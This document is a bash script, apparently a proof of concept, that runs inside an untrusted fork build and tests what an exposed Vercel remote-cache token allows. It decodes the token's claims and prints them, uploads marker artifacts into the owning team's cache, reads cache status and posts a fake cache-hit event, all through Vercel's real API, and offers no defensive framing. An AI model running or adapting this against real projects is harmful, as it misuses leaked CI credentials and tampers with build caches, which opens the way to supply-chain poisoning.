#!/usr/bin/env bash
# From inside a fork build: what can VERCEL_ARTIFACTS_TOKEN do? (writes a JSON fragment to stdout)
T="$VERCEL_ARTIFACTS_TOKEN"; O="$VERCEL_ARTIFACTS_OWNER"
pl=$(printf '%s' "$T" | cut -d. -f2 | tr '_-' '/+'); pad=$(( (4 - ${#pl} % 4) % 4 )); pl="$pl$(printf '=%.0s' $(seq 1 $pad 2>/dev/null))"
CLAIMS=$(printf '%s' "$pl" | base64 -d 2>/dev/null | python3 -c 'import json,sys;d=json.load(sys.stdin);[d.pop(k,None) for k in ("jti","sig","signature")];print(json.dumps(d))' 2>/dev/null || echo '"decode-failed"')
H1=gi0000000000a001; H2=gi0000000000a002
printf 'fork-build artifact %s %s' "$VERCEL_GIT_COMMIT_SHA" "$(date -u +%T)" > /tmp/art.bin
PUT1=$(curl -sS -m 20 -o /tmp/put1 -w '%{http_code}' -X PUT "https://api.vercel.com/v8/artifacts/$H1?teamId=$O" -H "Authorization: Bearer $T" -H 'Content-Type: application/octet-stream' --data-binary @/tmp/art.bin)
PUT2=$(curl -sS -m 20 -o /tmp/put2 -w '%{http_code}' -X PUT "https://api.vercel.com/v8/artifacts/$H2?teamId=$O&slug=x" -H "Authorization: Bearer $T" -H 'Content-Type: application/octet-stream' -H 'x-artifact-tag: ' --data-binary @/tmp/art.bin)
HEAD1=$(curl -sS -m 20 -o /dev/null -w '%{http_code}' -I "https://api.vercel.com/v8/artifacts/$H1?teamId=$O" -H "Authorization: Bearer $T")
GETKNOWN=$(curl -sS -m 20 -o /dev/null -w '%{http_code}' "https://api.vercel.com/v8/artifacts/fd7a65390000000000?teamId=$O" -H "Authorization: Bearer $T")
STATUS=$(curl -sS -m 20 "https://api.vercel.com/v8/artifacts/status?teamId=$O" -H "Authorization: Bearer $T" | head -c 200)
EVENTS=$(curl -sS -m 20 -o /dev/null -w '%{http_code}' -X POST "https://api.vercel.com/v8/artifacts/events?teamId=$O" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' --data '[{"sessionId":"x","source":"LOCAL","event":"HIT","hash":"gi0000000000a001","duration":1}]')
printf '{"claims":%s,"owner":"%s","put1":"%s %s","put2":"%s %s","head1":"%s","get_unknown":"%s","status":%s,"events":"%s"}' "$CLAIMS" "$O" "$PUT1" "$(head -c 120 /tmp/put1 | tr -d '\n"')" "$PUT2" "$(head -c 120 /tmp/put2 | tr -d '\n"')" "$HEAD1" "$GETKNOWN" "$(printf '%s' "$STATUS" | python3 -c 'import json,sys;s=sys.stdin.read();print(json.dumps(s))')" "$EVENTS"
